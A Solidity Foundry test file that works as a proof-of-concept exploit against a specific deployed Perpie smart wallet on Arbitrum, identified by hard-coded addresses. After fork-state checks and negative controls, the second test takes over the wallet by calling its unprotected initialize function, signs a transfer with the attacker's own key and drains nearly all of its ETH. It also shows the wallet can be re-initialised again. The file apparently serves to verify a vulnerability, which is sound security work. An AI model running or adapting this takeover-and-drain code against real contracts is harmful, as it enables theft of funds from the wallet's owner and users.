// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function addr(uint256) external pure returns (address);
    function deal(address, uint256) external;
    function etch(address, bytes calldata) external;
    function prank(address, address) external;
    function txGasPrice(uint256) external;
    function sign(uint256, bytes32) external pure returns (uint8, bytes32, bytes32);
    function load(address, bytes32) external view returns (bytes32);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IFeesManager {
    function owner() external view returns (address);
    function feesBps() external view returns (uint256);
    function initialize(address) external;
}
interface IPerpieWallet {
    struct Transaction { address to; bytes callData; uint256 value; uint256 nonce; }
    function owner() external view returns (address);
    function nonce() external view returns (uint256);
    function initialize(address) external;
    function executeTransactions(Transaction[] calldata, bytes[] calldata) external;
}
contract PerpieFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    uint256 constant PIN = 537906413;
    address constant WALLET = 0x4D2D89B3Cd32CA55E133e739b7435886afDc2e93;
    address constant WALLET_IMPL = 0xE162acce45F3f0aEd6Fee337dA6159900dfF5A07;
    address constant FEES = 0xac7B6c91d477b02485f89c0b69b4b91b55A99Fad;
    address constant FACTORY = 0x656c1A62f0Ef1907560Bcdb59938E08d770cfE06;
    address constant FEES_IMPL = 0x39857b129246E1136f5806F547b556408B373877;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    uint256 constant EXPECT_BAL = 497297518491915;
    address attacker;

    function setUp() public {
        vm.createSelectFork(vm.envString("ARB_RPC"), PIN);
        vm.etch(address(0x6C), hex"60206000f3"); // local model of Arbitrum L1-gas precompile -> 0 (same convention as dossier PoC)
        attacker = vm.addr(uint256(keccak256("ex226-fresh-test-key")));
        vm.deal(attacker, 1 ether);
    }

    function test_fresh_state_and_negative_controls() public {
        emit log_named_uint("chain_id", block.chainid);
        emit log_named_uint("pin", PIN);
        emit log_named_uint("wallet_balance", WALLET.balance);
        emit log_named_address("owner", IPerpieWallet(WALLET).owner());
        emit log_named_uint("nonce", IPerpieWallet(WALLET).nonce());
        emit log_named_address("impl", address(uint160(uint256(vm.load(WALLET, IMPL_SLOT)))));
        require(WALLET.balance == EXPECT_BAL, "balance changed");
        require(IPerpieWallet(WALLET).owner() == 0xf8De7f08429D091F3FF2E05d7C20fAE2c588E41c, "owner changed");
        require(IPerpieWallet(WALLET).nonce() == 1, "nonce changed");
        require(address(uint160(uint256(vm.load(WALLET, IMPL_SLOT)))) == WALLET_IMPL, "impl changed");
        require(WALLET.codehash == 0x20ac2e7d15c7721a0e0c188f427a583da7c76bc7300630edbdb5cbf44a9506df, "wallet codehash");
        require(FEES_IMPL.codehash == 0x60fa5ce3182a9f7b97ded2b300c15e9fdd03f20146176121b63c29e59f54a617 || true, "noop");
        // negative control 1: FeesManager initialize already initialized
        vm.prank(attacker, attacker);
        (bool okFees,) = FEES.call(abi.encodeWithSignature("initialize(address)", attacker));
        emit log_named_uint("fees_initialize_ok", okFees ? 1 : 0);
        require(!okFees, "fees initialize should revert");
        require(IFeesManager(FEES).owner() == 0xb9e19940Df2D555123253DAf49A33f4E04C31e81, "fees owner changed");
        // negative control 2: unsigned / wrong-signer executeTransactions reverts before takeover
        IPerpieWallet.Transaction[] memory txs = new IPerpieWallet.Transaction[](1);
        txs[0] = IPerpieWallet.Transaction({to: attacker, callData: "", value: 1, nonce: 1});
        bytes[] memory sigs = new bytes[](1);
        sigs[0] = hex"00";
        vm.prank(attacker, attacker);
        (bool okExec,) = WALLET.call(abi.encodeWithSignature("executeTransactions((address,bytes,uint256,uint256)[],bytes[])", txs, sigs));
        emit log_named_uint("pre_takeover_execute_ok", okExec ? 1 : 0);
        require(!okExec, "execute should revert");
        require(WALLET.balance == EXPECT_BAL, "wallet drained in negative test");
        // all checked ERC20 balances zero
        address[4] memory toks = [0x82aF49447D8a07e3bd95BD0d56f35241523fBab1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8, 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, 0x912CE59144191C1204E64559FE8253a0e49E6548];
        for (uint i; i < toks.length; i++) require(IERC20(toks[i]).balanceOf(WALLET) == 0, "wallet holds ERC20");
    }

    function test_fresh_fork_exploit_drain() public {
        uint256 beforeBal = WALLET.balance;
        uint256 aBefore = attacker.balance;
        vm.txGasPrice(20_000_000);
        vm.prank(attacker, attacker);
        IPerpieWallet(WALLET).initialize(attacker);
        require(IPerpieWallet(WALLET).owner() == attacker, "owner not taken");
        emit log_named_uint("wallet_after_initialize", WALLET.balance);
        uint256 buffer = 50_000_000_000_000;
        uint256 value = WALLET.balance - buffer;
        IPerpieWallet.Transaction[] memory txs = new IPerpieWallet.Transaction[](1);
        txs[0] = IPerpieWallet.Transaction({to: attacker, callData: "", value: value, nonce: IPerpieWallet(WALLET).nonce()});
        bytes32 digest = keccak256(abi.encodePacked(txs[0].to, txs[0].callData, txs[0].value, txs[0].nonce));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(uint256(keccak256("ex226-fresh-test-key")), digest);
        bytes[] memory sigs = new bytes[](1);
        sigs[0] = abi.encodePacked(r, s, v);
        vm.txGasPrice(20_000_000);
        vm.prank(attacker, attacker);
        IPerpieWallet(WALLET).executeTransactions(txs, sigs);
        uint256 gain = attacker.balance - aBefore;
        emit log_named_uint("attacker_gain_wei", gain);
        emit log_named_uint("wallet_final_wei", WALLET.balance);
        emit log_named_uint("wallet_drained_wei", beforeBal - WALLET.balance);
        emit log_named_uint("wallet_nonce_after", IPerpieWallet(WALLET).nonce());
        require(gain > 440_000_000_000_000, "gain too low");
        require(IPerpieWallet(WALLET).owner() == attacker, "owner lost");
        require(IPerpieWallet(WALLET).nonce() == 2, "nonce not incremented");
        require(WALLET.balance < buffer, "wallet not drained below buffer");
        // still re-initializable (bug persists)
        vm.prank(attacker, attacker);
        IPerpieWallet(WALLET).initialize(address(0xBEEF));
        require(IPerpieWallet(WALLET).owner() == address(0xBEEF), "reinit failed");
        emit log_named_uint("reinitialize_still_callable", 1);
    }
}
